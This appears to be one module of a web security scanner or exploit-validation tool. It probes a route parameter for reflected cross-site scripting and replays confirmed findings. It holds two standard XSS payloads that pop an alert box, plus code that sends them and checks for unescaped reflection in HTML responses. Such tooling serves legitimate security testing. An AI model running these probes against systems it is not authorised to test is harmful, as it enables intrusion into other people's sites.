"""Reflected XSS. Exploitable only if the payload comes back verbatim in an HTML response (JSON or
escaped output is safe)."""
import httpx

from .base import ctx_of, send, with_ctx

NAME, LABEL = "xss", "cross-site scripting (reflected)"
PAYLOADS = ["<svg onload=alert(1)>", '"><script>alert(1)</script>']


def make_exploit(route, param, payload=PAYLOADS[0], legit="hello", cfg=None, ctx=None):
    return with_ctx({"playbook": NAME, "route": route, "param": param, "payload": payload, "legit": legit}, ctx)


def _hit(base, route, param, payload, c=None):
    r = send(base, route, param, payload, **(c or {}))
    return "text/html" in r.headers.get("content-type", "") and payload in r.text


def probe(base, route, param, cfg=None, ctx=None) -> str:
    try:
        return "candidate" if any(_hit(base, route, param, p, ctx) for p in PAYLOADS) else "clean"
    except httpx.HTTPError:
        return "skipped"


def replay(base, exploit, cfg=None) -> dict:
    c = ctx_of(exploit)
    exploited = _hit(base, exploit["route"], exploit["param"], exploit["payload"], c)
    legit = send(base, exploit["route"], exploit["param"], exploit["legit"], **c)
    return {"exploited": exploited, "legit_ok": legit.status_code < 500 and len(legit.text) > 0,  # not "value reflected": the sink may be an error page
            "summary": f"payload reflected unescaped={exploited}, legit status={legit.status_code}"}
